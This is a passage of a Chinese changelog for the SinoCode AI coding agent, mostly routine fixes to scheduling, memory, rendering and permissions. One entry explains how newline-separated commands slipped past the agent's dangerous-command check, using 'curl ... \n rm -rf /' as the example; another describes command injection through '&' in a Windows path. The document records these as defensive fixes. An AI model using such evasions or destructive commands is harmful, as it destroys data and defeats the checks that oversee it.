- **updater 临时文件跨版本残留 / 校验失败不回滚**：下载临时文件名不含版本，旧版本残留会与新版混淆；SHA256 失败留下的坏包下次被复用。现在文件名带版本，校验失败即删除。
- **Dreaming 记忆未注入新建引擎**：记忆加载早于引擎创建，重建后未 `set_messages`，Dreaming 生成的初始消息丢失。现在引擎创建后回填。
- **换行符绕过危险命令检测**：危险命令判定按 `;` `&&` `|` 分段，但 `\n` / `\r` 分隔的多条命令被当作一条整体匹配，`curl ... \n rm -rf /` 之类可绕过。现在 `split_command_chain` 增加换行分隔符，`is_dangerous_impl` 顶层先分段再逐段递归判定。
- **后台输出 GBK 被截断**：后台进程用 `read_line` 读管道，Windows 控制台 GBK 输出含非 UTF-8 字节时整行读取失败，日志出现空行/丢内容。改为 `read_until(b'\n')` + `decode_output` 解码。
- **后台进程保留期按启动时间计算**：清理条件用 `handle.started_at`，长跑任务刚结束就被移出表，用户拿不到结果。新增 `finished_at`，仅在结束后满 60 秒才清理。
- **超时转后台后日志不再增长**：前台执行超时转后台时重建了日志文件，但读任务没有持有 `log_file`，后续输出全丢。现在把 handle 传入读任务同步追加，与 `spawn_background_process` 一致。
- **进程树读线程可永久挂起**：`process_tree` 用 `join()` 等读线程，孙进程继承管道句柄时读端永不 EOF，命令卡死。改为 `mpsc` + 有界 `drain_with_timeout`（5s 宽限，超时先 `terminate` 再等 1s，仍无则丢弃），并 `drop` 句柄而非 `join`。
- **MCP 并发请求响应被丢弃**：单 stdout 锁下按 id 匹配响应，不匹配的直接 `continue` 丢掉，另一并发 `call_tool` 只能空等 300s 超时。现在不匹配的响应按 id 暂存到 `early_responses`，对应请求到达时先取暂存。
- **MCP stderr 截断切在多字节字符中间**：1MB 截断按字节切片可能落在字符边界内导致 panic，现在按 `is_char_boundary` 对齐。
- **路径包含关系大小写口径不一致**：`resolve_path` / `check_path_permission` / `impl_core` 三处各用一套前缀比较，Windows 上盘符大小写不同即误判「越界」。新增 `strip_prefix_compat` 统一为「先剥离 verbatim 前缀 + 词法包含判定 + 按组件截断」。
- **GUI `open_path_external` 命令注入**：Windows 走 `cmd /c start` 拼接用户路径，路径里的 `&` 可注入命令；且未校验路径是否在项目根内。现在先 `validate_path_within_root`，Windows 改 `ShellExecuteW` 直接打开，macOS/Linux 用 `open` / `xdg-open` 传参。
- **GUI 全局替换破坏 CRLF**：`content.replace(old, new)` 会把 `\r\n` 归一为 `\n`，整文件换行风格被改写。改为 `split_inclusive('\n')` 逐段替换，保留原换行符。
- **GUI 多文件替换用截断预览当原文**：`replace_in_files` 用 `m.preview`（trim 且 200 字符截断）作为 `old_text`，长行只替换到前 200 字符。现在按 `m.line` 回读磁盘真实整行。
- **GUI 会话切换不同步后端指针**：关闭/切换标签只改前端 `activeSessionId`，后端 `current_session_id` 仍是旧会话，消息继续落到旧文件。新增 `switch_session` 命令（运行中拒绝切换、切换时触发 `SessionStop` 钩子、丢弃消息镜像、更新 `last_session_id`），前端在非运行态调用。
- **GUI 启动时标签恢复被清空**：持久化 effect 在恢复完成前就把空标签列表写回存储，重启后标签全丢。新增 `openSessionsRestoredRef` 闸门，恢复结束（含异常）后才允许持久化。
- **GUI 运行中载入历史卡「运行中」**：运行态下从历史载入会话只清事件不重置 `isRunning`。现在载入前拦截（提示先停止），并在 `applyLoadedSession` 内 `resetRunning()`。
- 新增 3 项回归测试：换行符作为命令分隔符、换行绕过危险命令被拦截、`strip_prefix_compat` 的包含语义。

## [1.0.508] — 2026-10-27

按代码审查报告（16 个变更文件、5 项发现）修复子代理分波调度与持久记忆的缺陷。1.0.507 的发行包构建早于本轮修复（CLI 产物时间戳先于修复落地），二进制不含这些改动；本版重新构建 CLI 与 GUI 发行包。

全量门禁：`cargo test --workspace --lib --bins` 3,772 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；改动文件 rustfmt 干净。

### 修复

- **分波调度补跨波总预算**：任务图分波执行此前每波独立重建 1200s 批墙钟，波数一多就线性叠加，顶穿异步工具等待上限（1800s）——到点后批次结果不再回填，聚合整批丢失、节点永挂 Running。现在 `collect_subagent_batch` 整批共享一个截止时刻（`SUBAGENT_BATCH_WALL_SECS`，为外层 1800s 留 600s 余量），每波只用剩余预算；耗尽即把未启动任务显式收口为失败并保留已完成结果。自动分批同样沿用同一截止时刻（此前文档写了「守总账」但没有实现）。
- **波次结果短数组不再空转**：结果数组短于槽位数时（JoinError 占位 / JoinSet 提前排空），旧实现 `continue` 既不推进 `finished` 也不减 `remaining`，下一轮就绪集仍含该 idx 但 `pending` 已被取走 → 空波立即返回 → 无限空转。现在缺失槽位合成失败结果并正常收口；执行器侧同时补齐所有未收槽位，保证返回值长度恒等于任务数。
- **批次进度不再回退**：每波曾各自重置 `batch_completed` 并以本波任务数为分母，前端会看到 3/3 → 1/2 回退。新增 `ParallelBatchScope`（截止时刻 + 进度起点/分母），分波与自动分批都把进度按整批口径单调上报。
- **手工删掉 `{{id:...}}` 后记忆章节重复 / 删除复活**：章节定位原本只认 id marker——用户手工删标记后，更新会追加第二个同 id 章节、删除删不掉旧章节，下次 `sync_from_markdown` 又把它当新条目导入。现在 `sync_entry_to_markdown` / `remove_entry_from_markdown` 增加「同类别 + 同标题且无标记」兜底匹配（删除路径补查 `title`），就地替换 / 移除。
- **中文单字检索词被误丢**：`extract_search_terms` 的注释写「丢弃单字符拉丁词」，实现却无条件丢弃所有单字符词（含中文单字），「查 bug」这类查询会丢「查」。现在只丢非 CJK 单字符，中文单字保留。
- 新增 3 项回归测试：作用域截止已过仍按槽位返回、无标记章节的删除、无标记章节的更新去重。

## [1.0.507] — 2026-10-26

本版收口 Pi 对标报告（`docs/pi-benchmark-deep-dive-2026-10-24.md`）发布前复查挖出的**五处「写了没接线 / 同一语义两套口径」**（报告 §11「P2 补漏」）：OAuth 令牌获取、`context_snapshot` 的 CLI 会话读写、GUI 审批对齐执行器、任务图生产侧事件与重启恢复接线、危险命令判定单一口径。报告 §11「P2 补漏」与 §13 证据索引同步刷新。

全量门禁：`cargo test --workspace --lib --bins` 3,769 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；`cargo fmt --all -- --check` 干净；GUI `tsc --noEmit` 零错误 + vitest 389 通过 / 1 跳过。

### 修复

- **OAuth 令牌获取接进生产请求路径**：仓内唯一在用的 OAuth 令牌（文心）走 client_credentials、拿不到 refresh_token，于是「跨进程锁 + 双检 + 轮转落盘」在生产上一行也没跑到，多进程冷启动各换一份令牌。现在 `OAuthTokenManager` 抽出锁内双检骨架 `acquire_under_lock`，`ensure_valid`（refresh_token 续期）与新增的 `ensure_valid_with`（本地无令牌也允许换取）共用它；文心 `get_access_token` 改为「内存缓存 → 管理器（读盘复用 / 过期则锁内重取并落盘）」。缺凭据仍映射 `ModelError::MissingApiKey`，不降级为普通 API 错误。新增 4 项单测：缓存命中不触发获取、缺失即获取并落盘、过期即替换、并发获取只发生一次。
- **CLI 会话落盘/恢复上下文快照**：上下文快照此前只有 GUI 一侧接线，CLI 落盘恒写 `context_snapshot: None`，`--resume` 只恢复消息、不恢复压缩状态——压缩摘要 / 分层摘要树 / 压缩次数全丢，resume 后上下文从零开始。现在 REPL 维护共享快照槽，引擎创建/重建后都装上（`set_context_snapshot_store`），关键节点自动发布最新快照；引擎重建（`/model`、`/style`）时把旧引擎快照搬进新引擎，压缩历史不随重建丢；退出自动保存、`/save`、`/export` 三条落盘路径都写入当前快照；`--resume` 从 `SessionData.context_snapshot` 恢复进引擎并回填共享槽。TUI 无 ContextManager、无压缩，其会话文件保持 `None` 属正确（不是缺口）。新增 2 项回归测试（core 侧「安装槽 → 发布 → 恢复」契约、CLI 侧「引擎缺席时回退共享槽」）。
- **GUI 审批对齐执行器**：GUI 执行器此前以 `permission_rules: Default::default()` 构建，`permissions.json` 在 GUI 路径从不读取；审批按钮只由 `isRunning` 把关，放行路径靠前端猜参数 key。现在权限规则经新增的共享加载器 `sinocode-tools/src/permission_io.rs` 进 GUI（CLI 侧同一加载器，`merge_settings_permissions` 同时并入 settings 里的权限），执行器对每个待审批工具给出 `can_grant` / `path_target` 判定并随事件下发；前端按判定门控按钮——安全门（危险命令 / 沙箱外 / 受保护文件）拦下且授权解不开时「允许」不可用，路径放行改走执行器的 `PATH_ARG_KEYS`，不再由前端猜 key；提交后按钮就地锁定，不接受二次提交。新增 6 项 GUI 单测。
- **任务图生产侧补齐事件 + 重启恢复接线**：任务图此前只有 `Created`/`Outcome` 两头，面板全程停在 `running(in-progress)`；`StateChanged`/`Checkpoint`/`AbortRequested`/`Restarted` 无生产者，`plan_restart` 仅测试可达，重启上限永不触发。现在阶段推进按 phase 去重后发 `StateChanged`（`Idle`/`Error` 不发，终态仍由外层 `Outcome` 收口），run 入口把用户目标截断（600 字符）写成首个 `Checkpoint`，用户取消补 `AbortRequested`；`TaskEventHost::open`（会话打开/重开）按 `plan_restart` 推导重启恢复并落盘：命中 `abandon_on_restart` 的任务被中止并级联到后代、落终态，仍存活的任务记一次重启（`Restarted`），父任务在子任务全终态后由 `Completing` 收尾为 `Terminal`。新增 2 项端到端测试（重开记一次重启 / 命中策略的任务落 Aborted 终态）。
- **任务事件落盘改单写者顺序推进**：并发子任务的事件此前各自 spawn 落盘，会竞争到达 `append_task_event`，后到的低 seq 事件被拒（skipped 增长）、图上丢失状态迁移。现在事件按 seq 顺序入队、由唯一后台写者顺序落盘；「父任务收尾」也从会话重开路径推广到每次落盘之后——运行中的父任务不再永远停在 `completing`。另补 `new_subagent_task_record`：子任务独占 `sub-<id>` 对话（per-conversation 粒度），`ownership = Task { parent }` 回放时进 `children` 索引，依赖非空则初始 `Waiting { AllSettled }`、依赖为空则 `Running { phase: "dispatched" }`。
- **危险命令判定收敛为单一口径**：预检说「危险命令被拒绝（即使用户已授权该工具）」、执行层说「危险命令被阻止」，同一件事两处理由。新增 `dangerous_command_reason` 作为唯一判定入口，5 处调用点（预检、前台执行、后台执行、MCP 撤销、导出）统一走它；新增回归测试钉住「预检理由 == 执行拦截理由」逐字相同。
- **工具参数 JSON 解析失败口径统一**：异步路径解析失败回退的 `{"__parse_error__": true}` 标记对象全仓无消费点（只喂依赖推断即被丢弃），模型只能看到工具自己的「缺少必需的路径参数」症状报错（1.0.506 会话实测 deepseek 流式输出 `"key"::` 双冒号笔误即此症状）；子代理与 TUI 循环更是静默回退空对象直接执行。现在与主循环同口径：`try_fix_truncated_json` 新增双冒号折叠（`"key"::` → `"key":`，仅折叠紧跟引号者、须整体重解析通过），修不好把「工具参数 JSON 解析失败且无法修复」作为工具结果回给模型；TUI 侧补配对 ToolCallResult（Start 已发，卡片不转圈）。新增双冒号修复与「最深祖先」回归测试。
- **「路径不存在」报错锚点取最深存在祖先**：`deepest_existing_ancestor` 实现与文档相反——向上走时每次命中都覆盖 nearest，返回的是盘根 `'D:\'` 而非最深存在祖先，1.0.506 会话实测 4 次 search_files 幻觉路径失败（`crates/sinocode-gui` ×2、`task/state_machine.rs`、`cli/src/render.rs`）的「最近的存在目录」提示完全失效，每次多耗一轮试错。改为自深向浅首个命中即返回，三处调用点（search_files 路径拦截 / read_file 文件不存在 / 写前检查）锚点落到真实目录；新增单测钉住最深语义。

## [1.0.506] — 2026-10-26

本版按 Pi 对标报告（docs/pi-benchmark-deep-dive-2026-10-24.md）一次性收口 **§9 TUI 渲染与输入内核（§9.13–§9.23）**、**会话—任务映射 M2–M5 全链路**、**进程内扩展 SDK §7.8 M1–M3**、**`--mode rpc` 自动化控制面 §7.9 M1**、**Skills/命令校验 §7.5**，另补 GUI 模型下拉分组。

全量门禁：`cargo test --workspace --lib --bins` 3,739 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零错误；`cargo fmt --all` 干净；GUI `tsc --noEmit` 零错误 + vitest 383 通过 / 1 跳过；文件体积棘轮 494 文件、10 预警（无越过 6,000 行上限）。

### 会话—任务映射（task graph M2–M5）

专项规划 `docs/plan-task-graph-conversation-mapping.md`（M0–M1 已随 v1.0.505 落地）。

- **M2 归属不变式**：任务只能归属于创建它的会话，图校验拒绝越权归属。
- **M3 图投影与 watch（`task/view.rs`）**：图只能由 `TaskGraph::replay` 回放事件流得到；`TaskGraphWatch` 增量 `advance` 与全量回放共用同一 seq 判据（`ReplayOutcome.expected_seq` 续接），前缀回放 + 增量推进与全量回放结果一致（≥1000 次随机序列等价性测试）；watch 按引用计数自动卸载。
- **M4 调度与阻塞原因（`task/sched.rs`）**：runnable 判定、`BlockedReason` 推导、`Clock` 注入；被中止的睡眠任务立即唤醒，不等待剩余时间。
- **M5 重启恢复（`task/restart.rs`）**：`plan_restart` 纯函数只读图、产出待落盘事件（图 = 事件流投影在重启路径同样成立）；`abandon_on_restart` 级联到全部后代，`restart_limit` 触顶转阻塞；端到端测试 `test_restart_recovery_matches_disk`（落盘 → 丢弃内存 → 重载 → 推导 → 再落盘 → 回放）。
- **M5 主循环接线 + 宿主落盘（A1+A2）**：`run_loop.rs` 三处事件边界（run 入口 `Created`、正常收尾 `Completed`、错误分支 `Failed`）经 `TaskEventSink` 触发；宿主 `TaskEventHost` 原子分配 seq 并追加落盘（`SessionData.task_events`，老会话零迁移），CLI 侧 `attach_task_event_sink` 装配（`--no-save` 跳过、引擎重建仅重挂、失败仅告警不阻塞主流程）。
- 持久化闭环（M1 后续）：`SessionData.task_events` 事件流落盘 + 15 处结构体初始化补齐 + 2 个集成测试（回放等价、老会话无字段不报错）。
- **消费侧入口**：`task/consume.rs` 新增 `TaskConsumeView`（`summary` 状态分布 / `lines` 每任务派生阻塞原因 / `render` 文本渲染），只读、无状态派生，阻塞原因由 M4 `Scheduler` 现算、不写任何 `task_event`；`TaskEventHost::consumption()` 暴露入口；CLI 新增 `/task-graph` 斜杠命令（含 `/help` 列表与详情、Tab 补全），未装配（`--no-save`）时降级提示；5 个单测（空图、状态分布、`MissingTask` 派生、`RestartLimit` 派生、渲染确定性）。
- **订阅式增量流**：`TaskGraphWatch` 挂 `tokio::sync::watch` 通道，`advance`/`try_advance` 成功即推新快照（初始值=当前快照，视图卸载后 receiver 报 `Closed`）；`TaskConsumeView::subscribe()` 转发同一通道；TUI 侧新增任务图侧面板（`SidePanel::TaskGraph`，订阅失效检测 + draw 时 pull 现算）。
- 口径说明：任务事件已随会话落盘、重启可回放，可经 `/task-graph`、TUI 面板、GUI `TaskGraphPanel` 只读查询；**订阅式推送（增量流）已落地**，但**阻塞变化回调（等价 Pi `subscribeBlocked`）未做**——阻塞原因仍由 `Scheduler` 无状态纯函数现算、消费者每次 pull；且任务图粒度为主任务级（无 per-conversation 子任务），故不宣称「完整任务图调度可用」。

### TUI：渲染内核统一（§9.13–§9.16）

- **渲染快照测试（§9.13）**：`TestBackend` 驱动真实 `ui()` 管线，9 项快照钉住 CJK 折行不丢字、宽字符双列、超长无空格行、审批条 80 列四键完整可见、光标显示宽度、窄终端不 panic；顺带修掉输入框光标「按字符数当列数」导致的 CJK 错位。§9.8 的「审批条 54 字符」口径更正为实测 77 物理列（那是字符数不是列数）。
- **ChatDocument 内容模型（§9.14）**：对话区行构建从 `render_chat_area` 整块平移为纯函数 `chat_doc::build`（含 `card_rows` 卡片首行映射）；App 侧 `chat_cache` + `sync_chat_cache` 按签名（含终端宽度）增量重建，渲染层从此「只画不改」，忘 sync 的调用方由 `debug_assert` 拦下。卡片聚焦滚动联动同时落地。
- **自管折行（§9.15）**：新增 `tui/wrap.rs`（纯函数 + 10 项单测）接管 word wrap、CJK 硬折（宽字符整字挪行不拆半）、跨断点样式保持；宽度口径与 ratatui 同源（unicode-width），折行语义从此自己定义，不再随依赖版本漂移。滚动与聚焦联动回到物理行口径。
- **零字符串拷贝（§9.16）**：新增 `tui/rows.rs` 自管行类型（span 文本 `Rc<str>`，构建期一次分配；`borrow_rows` 以 `Cow::Borrowed` 借用缓存构造 ratatui 行）——缓存命中路径每帧 `lines.clone()` 消失，每帧分配从 4N 降到 N，千行会话约 4× 改善。

### TUI：键位与多行输入（§9.17–§9.23）

- **键位表配置化（§9.17）**：24 个 `TuiAction` 声明式键位表 + `ModeSet` 按模式分发，支持 JSON 覆盖与同名冲突裁决（被摘除绑定的动作如实降级），`sinocode hotkeys` 导出当前生效表。底部提示条联动键位表：默认键位下三段文案逐字节保持历史硬编码（快照钉死、零视觉变化），一旦有动作被重绑或因冲突摘键，提示条改由键位表如实重排。
- **多行输入缓冲（§9.18）**：新增 `InsertNewline`（默认 `Alt+Enter` + `Ctrl+J`，`Enter` 仍发送，默认行为零变化）；`Ctrl+K`/`Ctrl+U` 改行感知 Emacs kill（行尾剪 `\n` 与下行拼接，连按两次清空当前行）；输入框渲染接入与对话区同一条折行管线，高度 3..8 自适应。同时收口 §9.6/§9.13 登记的「含 `\n` 光标行号错位」。
- **bracketed paste 多行粘贴（§9.19）**：TerminalGuard 开启括号粘贴模式（Drop 时关闭），终端整段粘贴合成一次 `Event::Paste` → 单帧插入（一次粘贴只记一次撤销）；CRLF 归一、剥尾换行，审批挂起与普通模式门控与按键一致。修掉此前「粘贴多行 = 逐行发送 Enter」的真缺陷。
- **大段粘贴折叠占位符（§9.23）**：≥3 行且 ≥800 字节的粘贴不再原样铺满输入框——缓冲里只写私用区哨兵，显示投影为 `[粘贴 N 行]`/`[粘贴 N 字符]`（单独着色），光标左右移、退格、词移动/删词、移行一律按整段处理；`send_message` 前 `expand` 回原文，模型与对话记录只见原文。输入框高度回落到一行。
- **diff 卡片化 + 面板联动（§9.20/§9.21）**：`write_file`/`edit_file` 的 ToolCallResult 解析 `--- 变更 diff ---` 段并入卡片展开体（行号右对齐格式先跳号再判符号，24 行截断，走零拷贝行管线），其他工具的 `+/-` 行不误读；Diff 面板内容跟随聚焦卡片（标题带目标文件），聚焦卡无 diff 段时明确告知，不回显别的调用的 diff；无聚焦卡时回落全局面板（旧行为不变）。
- **↑↓ 移行（§9.22）**：`MoveLineUp/Down` 只在编辑态占用 `↑`/`↓`，按「显示列」对齐在缓冲内移动光标（CJK 宽度与渲染一致）；走到缓冲首/末行边缘回退为滚动对话——同一物理键按 mode 分发，无新增状态。

### 扩展与自动化（§7.5/§7.8/§7.9）

- **Skills/命令校验与参数补齐（§7.5）**：skill 名称/描述两档校验（坏 name——空、含路径分隔符或空白——拒绝加载，空描述/超长只告警保留，刻意不强推 kebab-case 以容忍中文 skill 名）；命令 frontmatter 改真 YAML 解析（`serde_yaml` 替换逐行前缀匹配，列表/引号/多行可解析；`argument-hint: [file]` 是 flow sequence，故收 `Value` 再还原字面）；新增参数替换 `expand_parameters`（`$1..$9` 分词、`${N:-默认}`、`$@`/`$ARGUMENTS` 兼容，`$N` 后不跟数字才匹配，UTF-8 边界安全）。`<available_skills>` XML 注入评估后不做（跨生态模板兼容项，无需求支撑）。
- **进程内扩展 SDK M1–M3（§7.8）**：M1 Rust trait 内核（扩展点与宿主能力面）；M2 WASM 沙箱运行时（feature `extension-wasm` 门控，默认构建不引入依赖）；M3 manifest 分发与装配——`plugin.json` 的 `extension` 段解析（坏段宽容为 None 不阻断整包）、词法越界拒绝（绝对路径 / `..`）、`HOST_CAPABILITIES` 能力面核对、用户级 + 项目级目录发现；装配受**信任门**（未信任工作区的项目级 WASM 跳过，与 hooks 同闸；发现层返回全部、裁决在装配层，被拦的可见可诊断）与 **feature 门**（默认构建记 `SkippedNoFeature`，不阻断不静默）双重控制；加载失败记 `Failed` 并携可读原因；`plugin list` 在包行下补扩展能力行。版本协商走 interface 名内嵌版本 + 实例化期链接校验；安装链路零新增（整包复制天然带 `.wasm`）。
- **CI 覆盖 feature 组合（§7.8 尾注）**：`ci.yml` 新增 `features` job——`sinocode-plugins --features extension-wasm` 的 clippy（`-D warnings`）+ 测试（WASM 沙箱验收 10 项）+ workspace 带 feature 的 `cargo check`；默认 job 永不编译 feature 门控代码，「开」的一面从此进门禁。
- **`--mode rpc` JSONL 控制面 M1（§7.9）**：headless 循环重构为可复用地基（`AgentCore` + `TurnState` + `run_turn`，`run_headless` 变薄壳，事件序列与行为不变），rpc 与 headless 共享同一份循环；协议对齐 Pi（请求 `{id?, type, params}` 顶层 id、LF-only 严格 framing），四命令 `prompt`/`abort`/`get_state`/`get_messages`；busy 门（M1 不排队）、abort 双通道（取消令牌 + task abort）；stdin 逐行 → 分发 → 单一 mpsc → 单写 task，事件与响应不交错，工具日志走 tracing 不污染协议流。

### GUI

- **任务图消费入口**：后端 `get_task_graph` command（按会话 ID 查宿主，经 `TaskConsumeView` 派生只读快照）+ `TaskGraphDTO`；前端 `TaskGraphPanel`（summary 状态分布 + 任务行 + 阻塞原因），经 TitleBar 按钮 / 命令面板 / Editor tool-tab 三入口挂载；`agent-event` 驱动刷新 + 10s 轮询兜底。
- **模型下拉按 provider 分组**：新增 `gui/src/utils/modelGroups.ts` 纯函数（`buildSelectModelGroups` / `splitMagpieSubgroups` / `magpieModelDisplayName`）+ 9 项单测；ChatPanel 与 Settings 共用同一套分组，Magpie 再按上游二级分组，选项 `title` 保留完整模型 ID，选择时持久化 `default_provider`。
- **下线 dsh 免费网关引导**：移除设置页「在 Magpie 中接入 dsh 免费网关（可选）」引导块（SinoCode 不直接对接该第三方通道），CHANGELOG 同步删除对应条目。

### 修复

- **任务事件自死锁（此前事件从未推进到视图）**：`append_task_event` 持会话写锁时调用 `save_data`，后者再次获取同一把不可重入 `tokio Mutex` → 永久死锁；`TaskEventHost::emit_event` 的落盘任务永不完成，watch 永不推进，TUI/GUI 任务图面板恒为空图。改为 `save_data` 拆「持锁外壳 + `save_data_locked`」，锁内走无锁内部实现，保持读-改-写原子性。
- **僵尸任务收口（TUI + core 两条生产路径）**：TUI 侧只有正常收尾与迭代上限发 `Outcome`，推理失败（Err 分支）与用户中止直接返回，任务图永久留 `Running`——现改由 App 在 spawn 前分配任务 ID 并经参数传入 `run_agent_loop`，Err 分支发 `Outcome(failed)`，`abort_inference_task` 真正 abort 后补发 `Outcome(aborted)`。core 侧 `AgentLoop::run` 的十余条提前退出路径（取消/总超时/无产出超时/卡死与低产出止损/推理失败/Idle 兜底）同样漏收口，现统一在最外层 `run` 成对创建/收口，按取消标记或结果类型发一次 `Outcome`，GUI 与 CLI REPL 主路径同时受益。
- **死代码清理**：删除与 `types::new_agent_run_record` 重复的 task 侧实现。

### 已知未接线（发布前复查登记，见报告 §11「P2 补漏」）

复查结论：「对标规划已全部落地」**不成立**。四处「写了但没有生产接线」加一处「同一语义两套口径」已实测确认，本版按现状发布，修复排下一批：

- OAuth `ensure_valid` 只有测试调用方；wenxin provider 走裸 `load`/`save`，刷新链路未接。
- `context_snapshot` 只有 GUI 读写；CLI/TUI 恒传 `None`（`interactive.rs`/`repl/run.rs`/`tui.rs`/`slash/session.rs`），快照回读在主循环不可达。
- GUI 执行器以 `permission_rules: Default::default()` 构建，`permissions.json` 在 GUI 路径从不读取；审批按钮只由 `isRunning` 把关，文件路径靠多字段猜测。
- 任务图生产侧只发 `Created`/`Outcome`；`StateChanged`/`Checkpoint`/`AbortRequested`/`Restarted` 无生产者，`plan_restart` 仅测试可达。`generate_unified_patch` 的 `"patch"` 元数据同属只写不读。
- 危险命令仍是双口径：`check_permission` 对危险命令返回 `Some(reason)`，执行器却是硬拒——同一件事两处语义，尚未收敛为单一尺子。

（**后续**：以上五项已在 **1.0.507** 全部收口——见该版「修复」段与报告 §11「P2 补漏收口实施状态」。）

## [1.0.505] — 2026-10-25

本版按 Pi 对标报告（docs/pi-benchmark-deep-dive-2026-10-24.md）完成 **P2 全部收口与 P3 首项（模型协议 compat 配置化）**，外加一处权限语义收紧（deny 成为绝对禁止）。全量门禁：`cargo test --workspace --lib --bins` 3,596 通过 / 0 失败、集成 30 套全过、clippy `-D warnings` 零告警、GUI vitest 374 通过 / tsc 零错误。

### TUI（§9）

- **审批条四键可用性全部由执行器回答（§9.10）**：`[y]`（本次）/`[a]`（本会话）此前无条件可按，但安全门（危险命令/沙箱外/受保护文件）拦下的调用按了照样失败；`allowed_commands` 启用时按 `[y]` 还会拿到第二个审批错误、按 `[s]` 写的 allow 规则也解不开命令白名单门。现在 `grant_can_unblock`（y/a 共用）与 `allow_rule_can_unblock`（补命令白名单门）先问执行器，按键按不了就吞掉，审批条只显示真管用的键；`approve_once` 批准时把确认过的命令原文临时写进会话放行集，守卫 drop 一并撤销。
- **工具卡片化（§9.12）**：对话流内联卡片——折叠一行摘要（工具名 + 状态 + 耗时 + 参数首行），`o`/`O` 循环聚焦、`Enter`/`Space` 展开收起、`Esc` 取消聚焦；结果全文展开显示（2,000 字符截尾）。历史工具调用首次在对话流留痕（此前每轮清状态条，上轮调用无迹可寻）；同名工具并发调用按会话唯一键各归各卡。渲染层首批单测落在 `tui/render_card.rs`。
- **渲染层拆分（§9.9）**：`tui.rs` 3,069 → 2,771 行，渲染层拆到 `tui/render.rs` + `tui/render_card.rs`，行为零变化。

### 权限（§6/§9.10）

- **deny 成为绝对禁止（语义收紧）**：此前运行时授权压过规则 deny——deny 配置的工具被批准一次（含「始终允许」/全权模式）就永久失效，且执行期 full 模式连 deny 都跳过。现在 deny 检查抬到授权短路之前，预检/执行期/全权模式三处同步：显式配置的禁止高于任何授权与信任声明。TUI 的 `[y]`/`[a]` 在 deny 场景不再亮。

### 插件与扩展（§7）

- **settings.json hooks 统一注册入口（§7.3）**：`Hook::identity_key`（event|matcher|name）成为判定「同一个 hook」的单一尺子，修复同名 hook 在 hooks.json 与 settings.json 之间、两份 settings.json 之间被注册两次并**双执行**（副作用也是两遍）。
- **宿主扩展同名去重**：同名 id 的扩展按解析层 rank 去重（项目 `.sinocode` > `.claude`），被盖掉的来源进冲突报告；此前 `.claude` 的同名扩展是静默死数据。
- **冲突报告可见**：`plugin list` 末尾输出「⚠ 同名资源冲突」段——不翻日志也能看见「配置为什么没生效」。
- **Marketplace 依赖解析（§7.4）**：plugin.json 的 `dependencies` 从「有字段、零消费」到装主包时从同一市场递归补装（版本约束 `*`/`^`/`~`/`>=`/精确，循环截断、菱形只装一次、缺依赖不阻断主体）；CLI 与 GUI 市场安装全部接线。
- **GUI 来源展示与回滚**：插件面板包条目显示安装来源行（git/market + 提交短号），有上一版提交时亮「回滚上一版」按钮（作用域自动探测）。
- **Hook 事件对齐 + 死引擎删除（§7.7）**：补齐有真实触发点的生态事件 `PostCompact`/`PermissionRequest`/`PermissionDenied`（穷举测试扩到 20 变体）；删除第二套 core 死引擎 `hooks.rs`（934 行，零调用方），Hook 引擎与拒绝判定各只剩一处语义。

### 模型层（§8.7）

- **协议声明与厂商标识解耦**：`providers` 条目新增 `api = "openai"|"anthropic"`——自定义厂商名接 Anthropic/OpenAI 兼容端点（自建代理/私有部署）零代码，拼写错误早失败；缺省走历史映射，完全向后兼容。
- **compat 请求级开关**：条目新增 `[providers.compat]`——`reasoning_effort = false` 不向不认该字段的聚合网关发送（避免误导性 400），`stream_options = true|false` 三态显式控制（压过 host 白名单/配置默认），自动探测降级仍生效。

### 工程（§10.7/其他）

- **性能档位采样链删除**：`update_profile`/`sample_system`/`PerfPolicy`/系统采样 FFI 全部移除（真实进程零调用点、无入口驱动，自动降档不可达）；`set_tier`/`current_tier` 档位机制保留，误导注释修正。将来需要时接一个采样定时器即可。
- **task 图谱模块**：会话↔任务图谱（graph/ids/state/types，27 项单测），swarm/protocol 接线，为会话 v2 的任务视图铺路。
- **web 截断语义收敛（§7）**：`web_fetch` 正文改专用字符预算截断（UTF-8 边界安全、截断标记计入 max_length）；`truncate_output_smart` 文档口径修正。
- **子代理进度测试 flaky 修复（§10.7）**：根因是进程全局档位被兄弟测试改写导致批次被合法拆批；TierGuard + 不依赖分批的断言。
- CI 修正：push/PR 监听 `master`（此前监听不存在的 `main`）；发布预检：无测试通过不得发布、不再默认删历史 release。

## [1.0.504] — 2026-10-23

### 改进：按 Pi 双限语义迁移 `search_files` 输出截断（§7）

- `search_files` 的 ripgrep、fallback 与文件名搜索路径，以及 `list_directory`、`read_session_history`、`list_sessions` 的模型正文改用 `truncate_output_smart_v2`，同时遵守各自字节上限与统一 2000 行上限，并返回完整行。
- 保留 web 错误页短预览、命令诊断与后台输出等有独立语义的旧截断路径，后续按场景分批迁移。
- 验证：相关 `search_files`/截断测试及 sinocode-tools 全量测试通过。

## [1.0.503] — 2026-10-23

### 修复：上下文压缩反复改写历史头部摘要，击穿输入前缀缓存

- 第 2 层裁剪（`snip_compact_if_needed`）的折叠摘要位于历史最前部，旧实现每轮裁剪都重新生成：上一轮摘要被当成「最早用户指令」递归嵌进新摘要（截录上限 900 字符），`[文件读取记录汇总]` 也只增不减。头部字节每轮变化，其后全部前缀缓存作废，且摘要信息逐轮退化。
- 现在把连续出现在最前部的合成消息（折叠摘要 / 文件记录汇总）整体钉住：原字节、原位置保留，不参与本轮摘要生成；新摘要只描述本轮新增中段并追加在其后，文件 META 与已钉住汇总去重，不再重复插入汇总消息。已钉住摘要时根任务标签改为「本段最早用户指令」，避免张冠李戴。
- 顺带修复同一函数的既有缺陷：非系统消息已从 `messages` drain 后，若 middle 为空提前返回，原实现直接 `return false` 导致整段历史丢失；现在返回前原样还原。
- 回归测试：新增 `test_layer2_collapse_pins_existing_head_summary_across_growth`（红测已验证旧实现会重写头部摘要）、`test_layer2_meta_summary_is_pinned_not_regenerated`、`test_snip_compact_empty_middle_preserves_messages`；`context::tests` 137 项全通过。

### 移除：从未被消费的后台轮次摘要请求（aux:turn-digest）

